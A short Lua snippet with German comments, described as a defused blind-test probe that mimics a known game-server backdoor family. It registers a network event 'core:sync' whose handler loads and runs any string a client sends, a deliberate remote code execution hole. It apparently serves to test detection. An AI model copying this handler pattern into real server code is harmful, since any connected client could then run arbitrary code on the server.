-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Ereignis-RCE).
-- Keine Netzadresse, keine echte Nutzlast. Nicht einsetzen.
-- Muster: ein per RegisterNetEvent freigegebener Handler fuehrt den vom Client
-- gelieferten String als Code aus. Jeder verbundene Client kann das ausloesen.
RegisterNetEvent('core:sync')
AddEventHandler('core:sync', function(payload)
    local fn = load(payload)
    if fn then fn() end
end)
